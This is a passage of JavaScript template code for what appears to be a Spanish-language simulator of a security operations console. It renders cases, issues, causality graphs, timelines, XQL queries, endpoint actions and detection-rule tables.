        <div class="cx-detail"><div class="cx-chead"><div class="cx-ct">${btn('star-case', c.starred ? '★' : '☆', 'cx-dots', `aria-label="Destacar caso" aria-pressed="${!!c.starred}"`)}${btn(`menu|csev|${c.id}`, `${sev(c.sev)} ⌄`, 'cx-plain', 'aria-label="Cambiar gravedad" aria-haspopup="menu"')}${btn(`mscore|${c.id}`, c.score, 'cx-score', 'data-tip="Puntuación del caso, de 0 a 100. Clic: Manage Case Score (por qué tiene este puntaje)."')}<span class="cx-tag">Security</span> <b>ID-${c.id}</b><input id="cxCName" class="cx-cname" placeholder="Add case name" value="${esc(c.title || '')}" aria-label="Nombre del caso"></div>
          <p>🏷 ${esc(c.name)}</p>
          <div class="cx-crow"><span><b>${list.length}</b> Issues <span class="cx-sbar">${bar}</span></span><span>Sources: ${sources.map(s => `<span class="cx-tag">${esc(s)}</span>`).join('')}</span></div>
          <div class="cx-crow">Assigned ${btn(`menu|cassign|${c.id}`, `👤 ${esc(c.assignee)} ⌄`, 'cx-plain', 'aria-haspopup="menu"')}${c.assignee === 'Unassigned' ? link('assign', 'Assign to me') : ''}<span>Status ${btn(`menu|cstatus|${c.id}`, `${caseStatus(c)} ⌄`, 'cx-plain', 'aria-haspopup="menu"')}</span><span class="cx-muted">Open for ${c.open || 0} day${c.open === 1 ? '' : 's'}</span>${btn(`menu|case|${c.id}`, '⋮', 'cx-dots', 'aria-label="Acciones del caso" aria-haspopup="menu"')}</div></div>
        <div class="cx-tabs">${Object.keys(tabs).map(t => `<button type="button" data-cx="tab|${esc(t)}" class="${t === S.tab ? 'on' : ''}" aria-pressed="${t === S.tab}">${esc(t)}</button>`).join('')}</div>${tabs[S.tab]()}</div></div>`;
    },

    issues() {
      const f = { active: ['*All Issues', i => !i.excluded], high: ['Critical & High', i => !i.excluded && /critical|high/.test(i.severity)], star: ['Starred Issues', i => !i.excluded && i.starred], all: ['Including excluded', () => true] };
      const list = S.issues.filter(i => !i.insight).filter(f[S.filter][1]).filter(i => !S.ires || i.status !== 'Resolved').filter(i => S.ichips.every(c => (fv(i, c.k) === c.v) === (c.op === '='))).sort((a, b) => SEV.indexOf(a.severity) - SEV.indexOf(b.severity));
      const chip = (t, a) => `<span class="cx-fchip">${esc(t)} ${btn(a, '×', 'cx-ico', 'aria-label="Quitar el filtro"')}</span>`;
      return head('Issues', `Found ${list.length} out of ${S.issues.length} results${S.isel.length ? `, ${S.isel.length} Selected ${link('isclear', '(Clear Selection)')}` : ''}`)
        + `<div class="cx-row"><select data-cx-change="iview" class="cx-in" aria-label="Vista">${Object.entries(f).map(([k, v]) => `<option value="${k}" ${k === S.filter ? 'selected' : ''}>${v[0]}</option>`).join('')}</select><div class="cx-fbar"><span class="cx-fchip">Observation Time = Last 1M</span>${S.ires ? chip('Status != Resolved', 'ires') : ''}${S.ichips.map((c, n) => chip(`${ILABEL[c.k]} ${c.op} ${c.v}`, `ichipx|${n}`)).join('')}${btn('iclear', '🗑', 'cx-ico', 'aria-label="Borrar filtros" data-tip="Borrar todos los filtros"')}${btn('ireset', '↺', 'cx-ico', 'aria-label="Volver a los filtros iniciales" data-tip="Volver a los filtros iniciales"')}</div></div>`
        + issueTable(list) + '<p class="cx-muted">Clic derecho sobre una celda: Show rows with / Hide rows with ese valor. Con Alt + clic derecho aparece Debug issue.</p>';
    },

    causality() {
      const i = issue(S.issue);
      if (i.cloud) return cloudCard(i);
      const ch = chainOf(i), W = 168, H = 104, host = i.host_name, e = ep(host);
      const pos = {}; let row = 0;
      const place = (n, d) => { const kids = ch.nodes.filter(x => x.parent === n.id); const y = kids.length ? kids.map(k => place(k, d + 1)).reduce((a, b) => a + b, 0) / kids.length : row++; pos[n.id] = { x: d * W + 16, y: y * H + 30 }; return y; };
      place(ch.nodes.find(n => !n.parent), 0);
      const n = ch.nodes.find(x => x.id === S.node) || ch.nodes.find(x => x.issues.includes(i.alert_id)), z = S.zoom || 1;
      const w = Math.max(...Object.values(pos).map(p => p.x)) + W, h = row * H + 36;
      // Región del ataque: el CGO y todo lo que cuelga de él
      const under = id => [id, ...ch.nodes.filter(x => x.parent === id).flatMap(x => under(x.id))], reg = under(ch.cgo).map(id => pos[id]);
      const box = { x: Math.min(...reg.map(p => p.x)) - 10, y: Math.min(...reg.map(p => p.y)) - 22, w: Math.max(...reg.map(p => p.x)) - Math.min(...reg.map(p => p.x)) + 160, h: Math.max(...reg.map(p => p.y)) - Math.min(...reg.map(p => p.y)) + 86 };
      const pd = procOf(ch, n, host), evs = nodeEvents(ch, n, host), TYPES = [['All Actions', () => true], ['Process', r => r.event_type === 'PROCESS'], ['Network', r => r.event_type === 'NETWORK'], ['File', r => r.event_type === 'FILE'], ['Registry', r => r.event_type === 'REGISTRY']];
      const et = TYPES.find(t => t[0] === S.etab) || TYPES[0], rows = S.eview === 'Issues' ? [] : evs.filter(et[1]);
      const target = r => r.action_process_image_name || r.action_file_path || r.action_file_name || (r.action_remote_ip ? `${r.action_remote_ip}:${r.action_remote_port || ''}${r.action_external_hostname ? ` (${r.action_external_hostname})` : ''}` : '') || r.action_registry_key_name || '';
      const firstIssue = issue(n.issues[0] || i.alert_id);
      return `<div class="cx-cbar"><b>${esc(host)}</b><span><span class="cx-dotst ${e.endpoint_status === 'CONNECTED' ? 'on' : ''}"></span> ${cap(e.endpoint_status.toLowerCase())}${e.isolated ? ' · <em class="bad">Isolated</em>' : ''}</span><span class="cx-muted">MAC - IP: ${hexOf(host, 12).replace(/(..)(?!$)/g, '$1-').toUpperCase()} - ${e.ip_address}</span><b>${esc(n.name)}</b><span>PID ${pd.Pid}</span><span>Case ID: ${link(`case|${i.incident_id}`, i.incident_id)}</span><span class="cx-right">${btn(`menu|cact|${i.alert_id}`, 'Actions ▾', 'primary', 'aria-haspopup="menu"')}</span></div>
        <div class="cx-cgrid"><aside class="cx-cside"><div class="cx-seg">${['Information Overview', 'Forensics Highlights'].map(t => `<button type="button" data-cx="cside|${t}" class="${(S.cside || 'Information Overview') === t ? 'on' : ''}" aria-pressed="${(S.cside || 'Information Overview') === t}">${t}</button>`).join('')}</div>
          ${(S.cside || 'Information Overview') === 'Information Overview' ? `<h4>Issue</h4><dl class="cx-dl"><dt>Timestamp</dt><dd>${fmtDate(firstIssue._time)}</dd><dt>Issue Name</dt><dd>${esc(firstIssue.alert_name)}</dd><dt>Description</dt><dd>${esc(firstIssue.mitre_technique || firstIssue.alert_name)}</dd><dt>Source</dt><dd>${esc(firstIssue.alert_source)}</dd></dl>
            <h4>Process Details ${btn('copyproc', '⧉', 'cx-ico', 'aria-label="Copiar los datos del proceso"')}</h4><dl class="cx-dl cx-pd">${Object.entries(pd).map(([k, v]) => `<dt>${k}</dt><dd class="${k === 'Wildfire Score' ? verdict(v) : ''}">${k === 'Cmd' ? `<code>${esc(v)}</code>` : esc(v)}</dd>`).join('')}</dl>`
            : `<ul class="cx-why">${ch.nodes.filter(x => x.issues.length || x.wf !== 'Benign').map(x => `<li><b>${esc(x.name)}</b>: ${x.acts.map(a => esc(a[1])).join('; ')}</li>`).join('')}</ul>`}</aside>
        <div><div class="cx-row">${btn('zoom|in', '+', 'cx-dots', 'aria-label="Acercar"')}${btn('zoom|out', '−', 'cx-dots', 'aria-label="Alejar"')}${btn('zoom|fit', '⤢', 'cx-dots', 'aria-label="Centrar"')}<label class="cx-right"><input type="checkbox" data-cx-change="region" ${S.region ? 'checked' : ''}> Mostrar región del ataque</label></div>
        <div class="cx-scroll cx-graph"><div style="width:${w * z}px;height:${h * z}px"><div style="width:${w}px;height:${h}px;position:relative;transform:scale(${z});transform-origin:0 0">${S.region ? `<div class="cx-region" style="left:${box.x}px;top:${box.y}px;width:${box.w}px;height:${box.h}px"><span>Región del ataque</span></div>` : ''}<svg width="${w}" height="${h}" aria-hidden="true">${ch.nodes.filter(x => x.parent).map(x => { const a = pos[x.parent], b = pos[x.id]; return `<path d="M${a.x + 140} ${a.y + 28} C${a.x + 158} ${a.y + 28} ${b.x - 18} ${b.y + 28} ${b.x} ${b.y + 28}"/>`; }).join('')}</svg>
        ${ch.nodes.map(x => `<button type="button" class="cx-node ${x.id === n.id ? 'on' : ''} ${x.wf === 'Malware' ? 'mal' : ''}" style="left:${pos[x.id].x}px;top:${pos[x.id].y}px" data-cx="node|${x.id}" aria-pressed="${x.id === n.id}">${x.id === ch.cgo ? '<span class="cx-cgo">CGO</span>' : x.spawner ? '<span class="cx-cgo sp">Spawner</span>' : ''}${x.issues.length ? `<span class="cx-tri" data-tip="${x.issues.length} issue${x.issues.length > 1 ? 's' : ''}: ${esc(x.issues.map(k => issue(k).alert_name).join(', '))}">▲<i>${x.issues.length}</i></span>` : ''}<b>${x.name}</b><small>${x.time} · PID ${pidOf(x)}</small></button>`).join('')}</div></div></div>
        <p class="cx-why"><b>${esc(n.name)}${n.id === ch.cgo ? ' · Causality Group Owner' : ''}:</b> ${n.why}</p></div></div>
        <section class="cx-panel"><div class="cx-head"><h3>${esc(n.name)}</h3><select class="cx-in" data-cx-change="eview" aria-label="Qué eventos mostrar">${['All Events', 'Issues', 'Causality Events'].map(v => `<option ${v === (S.eview || 'All Events') ? 'selected' : ''}>${v}</option>`).join('')}</select></div>
          ${S.eview === 'Issues' ? table(['Timestamp', 'Issue Name', 'Severity', 'Source'], n.issues.map(k => issue(k)).map(x => `<tr><td>${fmtDate(x._time)}</td><td>${esc(x.alert_name)}</td><td>${sev(x.severity)}</td><td>${esc(x.alert_source)}</td></tr>`), 'Este proceso no generó issues.')
          : `<div class="cx-tabs">${TYPES.map(t => `<button type="button" data-cx="etab|${t[0]}" class="${t === et ? 'on' : ''}" aria-pressed="${t === et}">${t[0]} <b>${evs.filter(t[1]).length}</b></button>`).join('')}</div>
          ${table(['Timestamp', 'User Name', 'Initiated By', 'Initiated PID', 'Initiated TID', 'Action Type', 'Target'], rows.map(r => `<tr><td>${fmtDate(r._time)}</td><td>${esc(r.actor_effective_username)}</td><td>${esc(r.actor_process_image_name)}</td><td>${pd.Pid}</td><td>${pd.Pid + 4}</td><td>${esc(r.event_sub_type)}</td><td>${esc(target(r))}</td></tr>`), 'Sin eventos de este tipo para este proceso.')}`}</section>`;
    },

    timeline() {
      const i = issue(S.issue), ch = chainOf(i), host = i.host_name;
      const ns = ch.nodes, ts = ns.map(n => sec(n.time)), a = Math.min(...ts), span = Math.max(...ts) - a || 1;
      const x = t => 3 + (sec(t) - a) / span * 92;
      const color = id => { const s = issue(id); return s.severity === 'informational' ? 'blue' : /BIOC|Correlation/.test(s.alert_source) ? 'orange' : 'red'; };
      const n = ns.find(k => k.id === S.node) || ns.find(k => k.issues.includes(i.alert_id));
      const net = DATA.xdr_data.rows.filter(r => r.agent_hostname === host && r.event_type === 'NETWORK' && ns.some(k => k.name === r.actor_process_image_name)).map(r => ({ r, t: new Date(r._time).toISOString().slice(11, 19) })).filter(o => sec(o.t) >= a && sec(o.t) <= a + span);
      const dot = (k, cls, label, nth = 0) => `<button type="button" class="cx-dot ${cls} ${k.id === n.id ? 'on' : ''}" style="left:calc(${x(k.time)}% + ${nth * 22}px)" data-cx="dot|${k.id}" aria-label="${esc(label)}" data-tip="${esc(label)}. Clic para ver el detalle."></button>`;
      const all = ns.slice().sort((p, q) => sec(p.time) - sec(q.time)), list = S.rowid ? all.filter(k => k.id === S.rowid) : all;
      return `<div class="cx-tlhead"><div><b>${esc(host)}</b><div>${esc(n.name)} | ${pidOf(n)}</div><small class="cx-muted">Showing ${ns.filter(k => k.name === n.name).length} Instance${ns.filter(k => k.name === n.name).length > 1 ? 's' : ''}</small></div>
          <div class="cx-seg">${['60s', '1H', '24H', '7D', '1M', 'All'].map(t => `<button type="button" data-cx="tscale|${t}" class="${(S.tscale || '1H') === t ? 'on' : ''}" aria-pressed="${(S.tscale || '1H') === t}">${t}</button>`).join('')}</div><span class="cx-muted">${ns[0].time} – ${ns[ns.length - 1].time} UTC</span>${btn(`card|${i.alert_id}`, 'Open Causality View')}</div>
        <div class="cx-lane"><b>Issues</b><div>${ns.filter(k => k.issues.length).map(k => k.issues.map((id, nth) => dot(k, color(id), issue(id).alert_name, nth)).join('')).join('')}</div></div>
        <div class="cx-lane"><b>Process Execution</b><div>${ns.map(k => dot(k, 'ev', `${k.name} ${k.time}`)).join('')}</div></div>
        <div class="cx-lane"><b>Outgoing Connections</b><div>${net.map(o => `<span class="cx-dot net" style="left:${x(o.t)}%" data-tip="${esc(`${o.r.actor_process_image_name} → ${o.r.action_remote_ip}:${o.r.action_remote_port || ''} ${o.t}`)}"></span>`).join('')}</div></div>
        <div class="cx-fbar">${S.rowid ? `<span class="cx-fchip">Row ID = ${ns.findIndex(k => k.id === S.rowid) + 1} ${btn('rowidx', '×', 'cx-ico', 'aria-label="Quitar el filtro"')}</span>` : ''}<span class="cx-muted">Found ${list.length} out of ${all.length} results</span></div>
        ${table(['Timestamp', 'User Name', 'Initiated By', 'Action Type', 'Parent Process ID', 'Process', 'Command line'], list.map(k => { const p = ns.find(q => q.id === k.parent); return `<tr class="${k.id === n.id ? 'on' : ''}"><td>${k.time}</td><td>${esc(procOf(ch, k, host).Username)}</td><td>${p ? p.name : '—'}</td><td>PROCESS_START</td><td>${p ? pidOf(p) : '—'}</td><td>${k.name}</td><td><code>${esc(k.cmd)}</code></td></tr>`; }))}<p class="cx-why">${n.why}</p>`;
    },

    queries: () => head('Query Center', `<span id="cxFound">${found('queries')}</span>`, btn('xnew', '+ New XQL Query', 'primary') + btn('layout|queries', '⋮', 'cx-dots', 'aria-label="Elegir columnas"')) + grid('queries', 'No hay consultas con esos filtros.'),
    scheduled: () => head('Scheduled Queries', `<span id="cxFound">${found('sched')}</span>`, btn('layout|sched', '⋮', 'cx-dots', 'aria-label="Elegir columnas"')) + grid('sched', 'No hay consultas programadas. Se crean desde Query Center: clic derecho → Schedule.', i => S.sched[i].nextMs ? btn(`srun|${i}`, '⏩ Simular que llegó la hora') : ''),

    xql() {
      const q = S.q, r = q.res, tab = (t, on, a) => `<button type="button" data-cx="${a}|${t}" class="${on ? 'on' : ''}" aria-pressed="${on}">${t}</button>`;
      const results = () => {
        if (!r) return '<p class="cx-muted">Escribe una consulta y pulsa Run. Si no sabes cómo empezar, abre XQL Helper o Query Library.</p>';
        if (r.err) return `<p class="cx-why"><b class="bad">Error:</b> ${esc(r.err)}<br>${esc(r.hint)}</p>`;
        const rows = visible('res').map(x => x[0]);
        const graph = () => {
          if (!rows.length) return '<p>No hay datos que dibujar.</p>';
          // Con comp, la última columna ya trae el número; sin comp, se cuentan las filas por la columna elegida
          const vw = r.view && r.view.kind === 'graph' ? r.view : { xaxis: [], yaxis: [] }, comp = /\|\s*comp\b/.test(q.text) && r.columns.length > 1;
          const num = r.columns.includes(vw.yaxis[0]) ? vw.yaxis[0] : comp && r.columns.find(c => rows.every(x => typeof x[c] === 'number')), axis = vw.xaxis.filter(c => r.columns.includes(c)), keys = axis.length ? axis : r.columns.filter(c => c !== num);
          const col = r.columns.includes(q.gcol) ? q.gcol : keys.find(c => c !== '_time') || keys[0], sum = new Map();
          rows.forEach(x => { const k = num ? keys.map(c => cellText('res', x, c)).join(' · ') : cellText('res', x, col); sum.set(k, (sum.get(k) || 0) + (num ? x[num] : 1)); });
          const bars = [...sum].sort((a, b) => b[1] - a[1]).slice(0, 15);
          return (num ? '' : `<label>Contar por <select class="cx-in" data-cx-change="gcol">${keys.map(c => `<option ${c === col ? 'selected' : ''}>${esc(c)}</option>`).join('')}</select></label>`) + bars.map(([k, n]) => `<div class="cx-bar"><em>${esc(k)}</em><span><i style="width:${n / (bars[0][1] || 1) * 100}%"></i></span><b>${n}</b></div>`).join('');
        };
        const views = { Table: () => grid('res', 'La consulta no devolvió filas.'), Graph: graph, Advanced: () => rows.slice(0, 20).map(x => `<pre class="cx-json">${esc(JSON.stringify(x, null, 2))}</pre>`).join('') + (rows.length > 20 ? `<p class="cx-muted">Mostrando 20 de ${rows.length}.</p>` : '') };
        return `<div class="cx-seg">${Object.keys(views).map(v => tab(v, v === q.view, 'xview')).join('')}</div>` + head(esc(q.name), `<span id="cxFound">${found('res')}</span>`, link('widget', 'Save to Widget Library') + btn('export', '⤓', 'cx-dots', 'aria-label="Exportar resultados"')) + views[q.view]();
      };
      const tabs = {
        'Query Results': results,
        'XQL Helper': () => `<input id="cxHq" class="cx-in" type="search" placeholder="Buscar un comando, por ejemplo: replace" aria-label="Buscar en XQL Helper"><div class="cx-help">${STAGES.map((s, i) => `<button type="button" class="cx-qcard" data-cx="stage|${i}" data-tip="Clic: agrega el ejemplo a tu consulta."><b>${s[0]}</b><span>${s[2]}</span><code>${esc(s[1].trim())}</code></button>`).join('')}</div>`,
        'Query Library': () => table(['Query Name', 'Query Description'], S.library.map((l, i) => `<tr><td>${link(`lib|${i}`, esc(l.name))}</td><td><code>${esc(l.xql)}</code></td></tr>`)),
        'Schema': () => Object.entries(DATA).map(([k, d]) => `<details class="cx-ds" data-ds="${k}"><summary><b>${k}</b> <span class="cx-muted">${esc(d.description)}</span></summary><div class="cx-row">${d.schema.map(f => btn(`field|${f}`, f, 'cx-chip')).join('')}</div></details>`).join(''),
      };
      return `<section class="cx-panel cx-ed"><div class="cx-head"><b>${esc(q.name) || 'Start typing your query in the box below'}</b><span class="cx-right"><button type="button" class="cx-btn ${q.spl === null ? '' : 'on'}" data-cx="translate" aria-pressed="${q.spl !== null}">Translate to XQL <small>BETA</small></button>
        <label>Time frame: <select class="cx-in" data-cx-change="time">${Object.keys(TIMES).map(t => `<option ${t === q.time ? 'selected' : ''}>${t}</option>`).join('')}</select></label></span></div>
        ${q.spl === null ? '' : `<label>Búsqueda de Splunk<textarea id="cxSpl" class="cx-in cx-code" rows="2" spellcheck="false">${esc(q.spl)}</textarea></label><div class="cx-row">${btn('do-translate', 'Translate')}</div>`}
        <div class="cx-code-box"><pre id="cxGut" aria-hidden="true">${gutter(q.text)}</pre><textarea id="cxXql" class="cx-code" rows="${Math.max(5, q.text.split('\n').length + 1)}" spellcheck="false" wrap="off" aria-label="Consulta XQL" placeholder="dataset = xdr_data">${esc(q.text)}</textarea></div>
        <div class="cx-row cx-end">${link('xclear', 'Clear')}${btn('xsched', '🕒 Schedule')}${btn('saveas', 'Save as ▾', 'primary', 'aria-haspopup="menu"')}${btn('xrun', 'Run', 'primary')}</div></section>
        <div class="cx-tabs">${Object.keys(tabs).map(t => tab(t, t === q.tab, 'xtab')).join('')}</div>${tabs[q.tab]()}`;
    },

    starred: () => head('Starred Issues', `${S.stars.length} reglas`, btn('add-star', '+ Add Starring Configuration', 'primary')) + table(['Name', 'Condición', 'Issues que cumplen', 'Status'], S.stars.map(r => `<tr><td>${esc(r.name)}</td><td>${esc(r.field)} = ${esc(r.value)}</td><td>${S.issues.filter(i => i[r.field] === r.value).length}</td><td>Enabled</td></tr>`)),
    exclusions: () => head('Issue Exclusions', `${S.exclusions.length} reglas`) + table(['Regla', 'Motivo', 'Issues escondidos'], S.exclusions.map(r => `<tr><td>${esc(r.name)}</td><td>${esc(r.why)}</td><td>${r.n}</td></tr>`), 'Todavía no hay exclusiones. Se crean desde Issues: ⋮ → Manage Issue → Exclude Issue.') + `<div class="cx-cols"><section class="cx-panel"><h3>Exclusión</h3><p>Dejas de ver el aviso. El agente <b>sigue bloqueando</b>.</p></section><section class="cx-panel"><h3>Excepción</h3><p>El agente <b>deja de bloquear</b> ese caso. Baja tu seguridad: hazla lo más específica posible.</p></section></div>`,
    actions() {
      const v = S.aview, chip = (t, a) => `<span class="cx-fchip">${esc(t)} ${btn(a, '×', 'cx-ico', 'aria-label="Quitar el filtro"')}</span>`;
      if (v === 'all') return acnav(head('All Actions', `<span id="cxFound">${FOUND.act()}</span>`)
        + `<div class="cx-fbar">${S.aarch ? chip('Archived = No', 'aarchx') : ''}${S.aflt ? chip(`Endpoint Name = ${S.aflt}`, 'afltx') : ''}${btn('eor', '+OR', 'cx-ico', tipl('Agregar una condición alternativa'))}${btn('aclear', '🗑', 'cx-ico', tipl('Borrar todos los filtros'))}${btn('esave', '💾', 'cx-ico', tipl('Save filter'))}</div>`
        + table(['', 'CREATION TIME ↓', 'ACTION TYPE', 'DESCRIPTION', 'STATUS', ''], aRows().map(a => `<tr data-row="act|${a.id}" class="${S.asel.includes(a.id) ? 'on' : ''}"><td><label class="cx-ck"><input type="checkbox" data-cx="asel|${a.id}" ${S.asel.includes(a.id) ? 'checked' : ''} aria-label="Elegir la acción ${a.id}"></label></td><td>${fmtDate(a.ts)}</td><td>${esc(a.type)}</td><td>${esc(a.desc)}</td><td>${ast(a.status)} ${a.status}</td><td>${btn(`menu|act|${a.id}`, '⋮', 'cx-dots', `aria-label="Acciones de la acción ${a.id}" aria-haspopup="menu"`)}</td></tr>`), 'Ninguna acción cumple el filtro.')
        + '<p class="cx-muted">Pending: el equipo está desconectado y la acción espera. Expired: pasó el plazo y nunca se conectó. Failed: llegó al equipo y falló. Clic derecho (o ⋮) → Additional data abre el detalle.</p>');
      if (v === 'Endpoint Isolation') return acnav(head('Endpoint Isolation', `<span id="cxFound">${FOUND.eiso()}</span>`)
        + table(['ENDPOINT NAME', 'ENDPOINT ISOLATED', 'ISOLATION DATE', 'ISOLATION COMMENT', ''], isoRows().map(e => `<tr data-row="eiso|${e.endpoint_name}" class="${S.isosel === e.endpoint_name ? 'on' : ''}"><td><b>${e.endpoint_name}</b></td><td>Isolated</td><td>${e.isoDate ? fmtDate(e.isoDate) : '—'}</td><td>${esc(e.isoComment || '')}</td><td>${btn(`menu|eiso|${e.endpoint_name}`, '⋮', 'cx-dots', `aria-label="Acciones de ${e.endpoint_name}" aria-haspopup="menu"`)}</td></tr>`), 'Ningún equipo está aislado ahora. Aísla uno desde All Endpoints: Security Operations → Isolate Endpoint.')
        + '<p class="cx-muted">Clic derecho (o ⋮) sobre el equipo: Cancel Endpoint Isolation le devuelve la red. La otra forma es en el propio equipo, con Cytool.</p>');
      if (v === 'scripts') return acnav(head('Agent Script Library', `Found ${AGENT_SCRIPTS.length} results`) + table(['NAME', 'DESCRIPTION', 'PLATFORMS'], AGENT_SCRIPTS.map(x => `<tr><td><code>${x[0]}</code></td><td>${x[1]}</td><td>${x[2]}</td></tr>`)) + '<p class="cx-muted">Scripts que el agente ejecuta en el equipo (acción Endpoint Script Execution).</p>');
      const l = { 'Block List': S.blocklist, 'Allow List': S.allowlist, 'External Dynamic List': ['185.220.101.47', '45.83.12.9'], 'File Quarantine': [], 'Endpoint Blocked IP Addresses': [] }[v];
      return acnav(head(v, `Found ${l.length} results`) + table(['VALUE', 'STATUS'], l.map(x => `<tr><td><code>${esc(x)}</code></td><td>Applied</td></tr>`), 'No hay nada aplicado aquí ahora.'));
    },
    adetail() {
      const a = actById(S.adet), e = a.target && ep(a.target);
      return acnav(`<p>${link('aview|all', '‹ All Actions')}</p>` + head(`Detailed Results - ${esc(a.type)} (ID ${a.id})`) + `<dl class="cx-kv"><dt>Action</dt><dd>${esc(a.type)}</dd><dt>Creation Time</dt><dd>${fmtDate(a.ts)}</dd><dt>Status</dt><dd>${ast(a.status)} ${a.status}</dd><dt>Action Parameters</dt><dd>${esc(a.params || a.desc)}</dd></dl>`
        + `<h3>Actions</h3><p class="cx-muted" id="cxFound">${FOUND.adep()}</p>` + table(['ENDPOINT NAME', 'IP ADDRESSES', 'STATUS', 'ACTION LAST UPDATE', ''], e ? [`<tr data-row="adep|${a.id}" class="${S.adsel ? 'on' : ''}"><td><b>${e.endpoint_name}</b></td><td>${e.ip_address}</td><td>${ast(a.status)} ${a.status}</td><td>${fmtDate(a.ts + 95000)}</td><td>${btn(`menu|adep|${a.id}`, '⋮', 'cx-dots', `aria-label="Acciones de ${e.endpoint_name}" aria-haspopup="menu"`)}</td></tr>`] : [], 'Esta acción no corrió sobre equipos (por ejemplo, agregar a una lista).'));
    },

    endpoints() {
      const cols = ecols(), rows = eShown(), all = rows.length && rows.every(e => S.esel.includes(e.endpoint_name));
      const chips = S.efl.map((f, n) => `<span class="cx-fchip">${btn(`efunnel|${f.k}`, esc(`${ECOLS[f.k]} ${f.op} ${f.vs.join(', ')}`), 'cx-link', 'data-tip="Modify filter condition"')} ${btn(`eflx|${n}`, '×', 'cx-ico', 'aria-label="Quitar el filtro"')}</span>`).join('');
      const th = k => { const o = S.esort && S.esort.k === k ? (S.esort.dir > 0 ? '↑' : '↓') : '↓↑', on = S.efl.some(f => f.k === k); return `${ECOLS[k].toUpperCase()} ${btn(`esort|${k}`, o, 'cx-ico', tipl('Click arrows to sort endpoints'))}${btn(`efunnel|${k}`, '⏷', `cx-ico cx-fun ${on ? 'on' : ''}`, tipl(on ? 'Hay un filtro activo en esta columna' : 'Filtrar esta columna'))}`; };
      return head('All Endpoints', `<span id="cxFound">${FOUND.ep()}</span>`, btn('etokens', '🔑', 'cx-ico', tipl('Tokens and Passwords')) + btn('eexport', '⤓', 'cx-ico', tipl('Export to file')) + btn('erefresh', '⟳', 'cx-ico', tipl('Refresh')) + `<span class="cx-fcount" data-tip="Filtros activos">⏷ ${S.efl.length}</span>` + btn('ecols', '⋮', 'cx-dots', `${tipl('Column manager')} aria-haspopup="dialog"`))
        + `<div class="cx-fbar">${chips}${btn('eor', '+OR', 'cx-ico', tipl('Agregar una condición alternativa'))}${btn('eclear', '🗑', 'cx-ico', tipl('Borrar todos los filtros'))}${btn('esave', '💾', 'cx-ico', tipl('Save filter'))}${btn('erevert', 'Revert', 'cx-link', 'data-tip="Volver al filtro guardado"')}</div>`
        + table([`<label class="cx-ck"><input type="checkbox" data-cx="eselall" ${all ? 'checked' : ''} aria-label="Elegir todos"></label>`, ...cols.map(th), ''], rows.map(e => {
          const n = e.endpoint_name, on = S.esel.includes(n), live = e.endpoint_status === 'CONNECTED';
          return `<tr data-row="ep|${n}" class="${on ? 'on' : ''}"><td><label class="cx-ck"><input type="checkbox" data-cx="esel|${n}" ${on ? 'checked' : ''} aria-label="Elegir ${n}"></label></td>${cols.map(k => `<td class="cx-cell" data-k="${k}">${ecell(e, k)}</td>`).join('')}<td><span class="cx-hov">${btn(`qiso|${n}`, '⊘', 'cx-ico', `${tipl('Isolate Endpoint')} ${e.isolated ? 'disabled' : ''}`)}${btn(`qterm|${n}`, '▭', 'cx-ico', `${tipl('Initiate Live Terminal')} ${live ? '' : 'disabled'}`)}${btn(`qasset|${n}`, '‹›', 'cx-ico', tipl('Open Asset View'))}${btn(`eissues|${n}`, '🔍', 'cx-ico', tipl('View Related Issues'))}</span>${btn(`menu|ep|${n}`, '⋮', 'cx-dots', `aria-label="Acciones de ${n}" aria-haspopup="menu"`)}</td></tr>`;
        }), 'Ningún equipo cumple el filtro. Mira los embudos negros: ahí hay filtros activos.')
        + '<p class="cx-muted">Clic derecho sobre una fila (o ⋮): Endpoint Control, Security Operations y Endpoint Data. Al pasar el mouse por una fila aparecen atajos al final.</p>';
    },

    terminal() {
      const ch = CHAINS[S.host], procs = ch ? ch.nodes : [];
      return head(`Live Terminal · ${esc(S.host)}`, ep(S.host).isolated ? 'Equipo aislado: la sesión con Cortex sigue activa' : 'Conectado', btn('go|endpoints', 'Disconnect')) + table(['Proceso', 'Command line', 'WildFire', ''], procs.map(p => { const dead = S.killed[`${S.host}|${p.id}`]; return `<tr class="${dead ? 'dead' : ''}"><td>${p.name}</td><td><code>${esc(p.cmd)}</code></td><td>${p.wf}</td><td>${dead ? 'Terminado' : btn(`kill|${p.id}`, 'Terminate process')}</td></tr>`; }), 'Sin procesos destacados en este equipo.')
        + `<div class="cx-term" aria-live="polite">${S.term.map(([c, o]) => `<pre>&gt; ${esc(c)}\n${esc(o)}</pre>`).join('')}<form data-cx-form="term"><label for="cxTermIn">&gt;</label><input id="cxTermIn" autocomplete="off" spellcheck="false" aria-label="Comando" placeholder="whoami, ipconfig, tasklist, netstat"></form></div>`;
    },

    rules() {
      const tabs = {
        IOC: () => table(['Indicador', 'Tipo', 'Severity', 'Coincidencias'], S.ioc.map(r => `<tr><td>${esc(r.v)}</td><td>${r.type}</td><td>${r.sev}</td><td>${matchIoc(r.v)}</td></tr>`)) + '<p class="cx-muted">Un IOC es un dato fijo. Si el atacante cambia de IP, deja de servir.</p>',
        BIOC: () => `<div class="cx-row">${btn('add-bioc', '+ Add BIOC', 'primary')}</div>` + table(['Name', 'Type', 'Severity', 'Behavior', 'Coincidencias', 'Prevención', ''], S.bioc.map((r, k) => `<tr data-row="bioc|${k}"><td>${esc(r.name)}</td><td>${esc(r.type)}</td><td>${sev(r.sev.toLowerCase())}</td><td><code>${esc(r.behavior)}</code></td><td>${r.hits}${r.fp ? ` <span class="bad" data-tip="Coincidencias que son trabajo normal">(${r.fp} falsos positivos)</span>` : ''}</td><td>${r.profiles.length ? `Bloquea · ${esc(r.profiles.join(', '))}` : 'Solo detecta'}</td><td>${btn(`menu|bioc|${k}`, '⋮', 'cx-dots', `aria-label="Acciones de ${esc(r.name)}" aria-haspopup="menu"`)}</td></tr>`)) + '<p class="cx-muted">Clic derecho o ⋮ sobre una regla: Add to restrictions profile la convierte en regla de prevención personalizada.</p>',
